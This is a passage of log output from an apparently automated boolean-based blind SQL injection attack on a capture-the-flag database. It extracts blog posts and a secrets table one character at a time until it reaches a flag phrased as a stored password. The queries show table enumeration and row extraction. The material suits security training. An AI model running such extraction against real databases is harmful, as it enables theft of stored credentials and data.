    Pos 12: 'p' -> Sed ut persp
    Pos 13: 'i' -> Sed ut perspi
    Pos 14: 'c' -> Sed ut perspic
    Pos 15: 'i' -> Sed ut perspici
    Pos 16: 'a' -> Sed ut perspicia
    Pos 17: 't' -> Sed ut perspiciat
    Pos 18: 'i' -> Sed ut perspiciati
    Pos 19: 's' -> Sed ut perspiciatis
    Pos 20: ' ' -> Sed ut perspiciatis 
    Pos 21: 'u' -> Sed ut perspiciatis u
    Pos 22: 'n' -> Sed ut perspiciatis un
    Pos 23: 'd' -> Sed ut perspiciatis und
    Pos 24: 'e' -> Sed ut perspiciatis unde
    Pos 25: ' ' -> Sed ut perspiciatis unde 
    Pos 26: 'o' -> Sed ut perspiciatis unde o
    Pos 27: 'm' -> Sed ut perspiciatis unde om
    Pos 28: 'n' -> Sed ut perspiciatis unde omn
    Pos 29: 'i' -> Sed ut perspiciatis unde omni
    Pos 30: 's' -> Sed ut perspiciatis unde omnis
    Pos 31: ' ' -> Sed ut perspiciatis unde omnis 
    Pos 32: 'i' -> Sed ut perspiciatis unde omnis i
    Pos 33: 's' -> Sed ut perspiciatis unde omnis is
    Pos 34: 't' -> Sed ut perspiciatis unde omnis ist
    Pos 35: 'e' -> Sed ut perspiciatis unde omnis iste
    Pos 36: ' ' -> Sed ut perspiciatis unde omnis iste 
    Pos 37: 'n' -> Sed ut perspiciatis unde omnis iste n
    Pos 38: 'a' -> Sed ut perspiciatis unde omnis iste na
    Pos 39: 't' -> Sed ut perspiciatis unde omnis iste nat
    Pos 40: 'u' -> Sed ut perspiciatis unde omnis iste natu
    Pos 41: 's' -> Sed ut perspiciatis unde omnis iste natus
    Pos 42: ' ' -> Sed ut perspiciatis unde omnis iste natus 
    Pos 43: 'e' -> Sed ut perspiciatis unde omnis iste natus e
    Pos 44: 'r' -> Sed ut perspiciatis unde omnis iste natus er
    Pos 45: 'r' -> Sed ut perspiciatis unde omnis iste natus err
    Pos 46: 'o' -> Sed ut perspiciatis unde omnis iste natus erro
    Pos 47: 'r' -> Sed ut perspiciatis unde omnis iste natus error
    Pos 48: ' ' -> Sed ut perspiciatis unde omnis iste natus error 
    Pos 49: 's' -> Sed ut perspiciatis unde omnis iste natus error s
    Pos 50: 'i' -> Sed ut perspiciatis unde omnis iste natus error si
    Pos 51: 't' -> Sed ut perspiciatis unde omnis iste natus error sit
    Pos 52: ' ' -> Sed ut perspiciatis unde omnis iste natus error sit 
    Pos 53: 'v' -> Sed ut perspiciatis unde omnis iste natus error sit v
    Pos 54: 'o' -> Sed ut perspiciatis unde omnis iste natus error sit vo
    Pos 55: 'l' -> Sed ut perspiciatis unde omnis iste natus error sit vol
    Pos 56: 'u' -> Sed ut perspiciatis unde omnis iste natus error sit volu
    Pos 57: 'p' -> Sed ut perspiciatis unde omnis iste natus error sit volup
    Pos 58: 't' -> Sed ut perspiciatis unde omnis iste natus error sit volupt
    Pos 59: 'a' -> Sed ut perspiciatis unde omnis iste natus error sit volupta
    Pos 60: 't' -> Sed ut perspiciatis unde omnis iste natus error sit voluptat
    Pos 61: 'e' -> Sed ut perspiciatis unde omnis iste natus error sit voluptate
    Pos 62: 'm' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem
    Pos 63: ' ' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem 
    Pos 64: 'a' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem a
    Pos 65: 'c' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem ac
    Pos 66: 'c' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem acc
    Pos 67: 'u' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accu
    Pos 68: 's' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accus
    Pos 69: 'a' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusa
    Pos 70: 'n' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusan
    Pos 71: 't' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusant
    Pos 72: 'i' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusanti
    Pos 73: 'u' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantiu
    Pos 74: 'm' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium
    Pos 75: ' ' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium 
    Pos 76: 'd' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium d
    Pos 77: 'o' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium do
    Pos 78: 'l' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium dol
    Pos 79: 'o' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium dolo
    Pos 80: 'r' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium dolor
    Pos 81: 'e' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium dolore
    Pos 82: 'm' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium dolorem
    Pos 83: 'q' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremq
    Pos 84: 'u' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremqu
    Pos 85: 'e' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque
    Pos 86: ' ' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque 
    Pos 87: 'l' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque l
    Pos 88: 'a' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque la
    Pos 89: 'u' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque lau
    Pos 90: 'd' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque laud
    Pos 91: 'a' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque lauda
    Pos 92: 'n' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque laudan
    Pos 93: 't' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque laudant
    Pos 94: 'i' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque laudanti
    Pos 95: 'u' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque laudantiu
    Pos 96: 'm' -> Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque laudantium
    content: Sed ut perspiciatis unde omnis iste natus error sit voluptatem accusantium doloremque laudantium

  --- Row 4 ---
[*] Extracting from: SELECT id FROM blog_post LIMIT 1 OFFSET 3...
    Pos 1: '4' -> 4
    id: 4
[*] Extracting from: SELECT title FROM blog_post LIMIT 1 OFFSET 3...
    Pos 1: 'L' -> L
    Pos 2: 'o' -> Lo
    Pos 3: 'r' -> Lor
    Pos 4: 'e' -> Lore
    Pos 5: 'm' -> Lorem
    Pos 6: ' ' -> Lorem 
    Pos 7: 'i' -> Lorem i
    Pos 8: 'p' -> Lorem ip
    Pos 9: 's' -> Lorem ips
    Pos 10: 'u' -> Lorem ipsu
    Pos 11: 'm' -> Lorem ipsum
    title: Lorem ipsum
[*] Extracting from: SELECT content FROM blog_post LIMIT 1 OFFSET 3...
    Pos 1: 'L' -> L
    Pos 2: 'o' -> Lo
    Pos 3: 'r' -> Lor
    Pos 4: 'e' -> Lore
    Pos 5: 'm' -> Lorem
    Pos 6: ' ' -> Lorem 
    Pos 7: 'i' -> Lorem i
    Pos 8: 'p' -> Lorem ip
    Pos 9: 's' -> Lorem ips
    Pos 10: 'u' -> Lorem ipsu
    Pos 11: 'm' -> Lorem ipsum
    Pos 12: ' ' -> Lorem ipsum 
    Pos 13: 'd' -> Lorem ipsum d
    Pos 14: 'o' -> Lorem ipsum do
    Pos 15: 'l' -> Lorem ipsum dol
    Pos 16: 'o' -> Lorem ipsum dolo
    Pos 17: 'r' -> Lorem ipsum dolor
    Pos 18: ' ' -> Lorem ipsum dolor 
    Pos 19: 's' -> Lorem ipsum dolor s
    Pos 20: 'i' -> Lorem ipsum dolor si
    Pos 21: 't' -> Lorem ipsum dolor sit
    Pos 22: ' ' -> Lorem ipsum dolor sit 
    Pos 23: 'a' -> Lorem ipsum dolor sit a
    Pos 24: 'm' -> Lorem ipsum dolor sit am
    Pos 25: 'e' -> Lorem ipsum dolor sit ame
    Pos 26: 't' -> Lorem ipsum dolor sit amet
    content: Lorem ipsum dolor sit amet

======================================================================
  TABLE: super_s_sof_secrets
======================================================================

[*] Getting column count...
[+] 2 columns

[*] Extracting column names...
[*] Extracting from: SELECT name FROM pragma_table_info('super_s_sof_secrets') LI...
    Pos 1: 'i' -> i
    Pos 2: 'd' -> id
  [+] Column 1: 'id'
[*] Extracting from: SELECT name FROM pragma_table_info('super_s_sof_secrets') LI...
    Pos 1: 's' -> s
    Pos 2: 'e' -> se
    Pos 3: 'c' -> sec
    Pos 4: 'r' -> secr
    Pos 5: 'e' -> secre
    Pos 6: 't' -> secret
  [+] Column 2: 'secret'

[*] Counting rows...
[+] 1 rows

[*] Extracting data from rows...

  --- Row 1 ---
[*] Extracting from: SELECT id FROM super_s_sof_secrets LIMIT 1 OFFSET 0...
    Pos 1: '1' -> 1
    id: 1
[*] Extracting from: SELECT secret FROM super_s_sof_secrets LIMIT 1 OFFSET 0...
    Pos 1: 'I' -> I
    Pos 2: 'n' -> In
    Pos 3: ' ' -> In 
    Pos 4: 'c' -> In c
    Pos 5: 'a' -> In ca
    Pos 6: 's' -> In cas
    Pos 7: 'e' -> In case
    Pos 8: ' ' -> In case 
    Pos 9: 'I' -> In case I
    Pos 10: ' ' -> In case I 
    Pos 11: 'f' -> In case I f
    Pos 12: 'o' -> In case I fo
    Pos 13: 'r' -> In case I for
    Pos 14: 'g' -> In case I forg
    Pos 15: 'e' -> In case I forge
    Pos 16: 't' -> In case I forget
    Pos 17: ' ' -> In case I forget 
    Pos 18: 'm' -> In case I forget m
    Pos 19: 'y' -> In case I forget my
    Pos 20: ' ' -> In case I forget my 
    Pos 21: 'p' -> In case I forget my p
    Pos 22: 'a' -> In case I forget my pa
    Pos 23: 's' -> In case I forget my pas
    Pos 24: 's' -> In case I forget my pass
    Pos 25: 'w' -> In case I forget my passw
    Pos 26: 'o' -> In case I forget my passwo
    Pos 27: 'r' -> In case I forget my passwor
    Pos 28: 'd' -> In case I forget my password
    Pos 29: ' ' -> In case I forget my password 
    Pos 30: 'i' -> In case I forget my password i
    Pos 31: 's' -> In case I forget my password is
    Pos 32: ':' -> In case I forget my password is:
    Pos 33: ' ' -> In case I forget my password is: 
    Pos 34: 'S' -> In case I forget my password is: S
    Pos 35: 'S' -> In case I forget my password is: SS
    Pos 36: 'o' -> In case I forget my password is: SSo
    Pos 37: 'f' -> In case I forget my password is: SSof
    Pos 38: '{' -> In case I forget my password is: SSof{
    Pos 39: 'I' -> In case I forget my password is: SSof{I
    Pos 40: '_' -> In case I forget my password is: SSof{I_
    Pos 41: 'a' -> In case I forget my password is: SSof{I_a
    Pos 42: 'm' -> In case I forget my password is: SSof{I_am
    Pos 43: '_' -> In case I forget my password is: SSof{I_am_
    Pos 44: 'j' -> In case I forget my password is: SSof{I_am_j
    Pos 45: 'u' -> In case I forget my password is: SSof{I_am_ju
    Pos 46: 's' -> In case I forget my password is: SSof{I_am_jus
    Pos 47: 't' -> In case I forget my password is: SSof{I_am_just
    Pos 48: '_' -> In case I forget my password is: SSof{I_am_just_
    Pos 49: 'p' -> In case I forget my password is: SSof{I_am_just_p
    Pos 50: 'a' -> In case I forget my password is: SSof{I_am_just_pa
    Pos 51: 'r' -> In case I forget my password is: SSof{I_am_just_par
    Pos 52: 't' -> In case I forget my password is: SSof{I_am_just_part
    Pos 53: 'i' -> In case I forget my password is: SSof{I_am_just_parti
    Pos 54: 'a' -> In case I forget my password is: SSof{I_am_just_partia
    Pos 55: 'l' -> In case I forget my password is: SSof{I_am_just_partial
    Pos 56: 'l' -> In case I forget my password is: SSof{I_am_just_partiall
    Pos 57: 'y' -> In case I forget my password is: SSof{I_am_just_partially
    Pos 58: '_' -> In case I forget my password is: SSof{I_am_just_partially_
    Pos 59: 'b' -> In case I forget my password is: SSof{I_am_just_partially_b
    Pos 60: 'l' -> In case I forget my password is: SSof{I_am_just_partially_bl
    Pos 61: 'i' -> In case I forget my password is: SSof{I_am_just_partially_bli
    Pos 62: 'n' -> In case I forget my password is: SSof{I_am_just_partially_blin
    Pos 63: 'd' -> In case I forget my password is: SSof{I_am_just_partially_blind
    Pos 64: '_' -> In case I forget my password is: SSof{I_am_just_partially_blind_
    Pos 65: 's' -> In case I forget my password is: SSof{I_am_just_partially_blind_s
    Pos 66: 'i' -> In case I forget my password is: SSof{I_am_just_partially_blind_si
    Pos 67: 'n' -> In case I forget my password is: SSof{I_am_just_partially_blind_sin
    Pos 68: 'c' -> In case I forget my password is: SSof{I_am_just_partially_blind_sinc
    Pos 69: 'e' -> In case I forget my password is: SSof{I_am_just_partially_blind_since
    Pos 70: '_' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_
    Pos 71: 'I' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I
    Pos 72: '_' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_
    Pos 73: 'c' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_c
    Pos 74: 'a' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_ca
    Pos 75: 'n' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can
    Pos 76: '_' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_
    Pos 77: 'g' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_g
    Pos 78: 'E' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gE
    Pos 79: 't' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt
    Pos 80: '_' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_
    Pos 81: 'y' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_y
    Pos 82: 'o' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yo
    Pos 83: 'U' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoU
    Pos 84: 'r' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr
    Pos 85: '_' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_
    Pos 86: 'd' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_d
    Pos 87: 'a' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_da
    Pos 88: 't' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_dat
    Pos 89: 'A' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA
    Pos 90: '_' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_
    Pos 91: 'u' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_u
    Pos 92: 's' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_us
    Pos 93: 'i' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_usi
    Pos 94: 'n' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_usin
    Pos 95: 'g' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using
    Pos 96: '_' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_
    Pos 97: 'B' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_B
    Pos 98: 'o' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Bo
    Pos 99: 'o' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boo
    Pos 100: 'l' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Bool
    Pos 101: 'e' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boole
    Pos 102: 'a' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolea
    Pos 103: 'n' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean
    Pos 104: '_' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_
    Pos 105: 'I' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_I
    Pos 106: 'n' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_In
    Pos 107: 'j' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_Inj
    Pos 108: 'e' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_Inje
    Pos 109: 'c' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_Injec
    Pos 110: 't' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_Inject
    Pos 111: 'i' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_Injecti
    Pos 112: 'o' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_Injectio
    Pos 113: 'n' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_Injection
    Pos 114: 's' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_Injections
    Pos 115: '}' -> In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_Injections}
    secret: In case I forget my password is: SSof{I_am_just_partially_blind_since_I_can_gEt_yoUr_datA_using_Boolean_Injections}

======================================================================
  Extraction Complete!
======================================================================
"""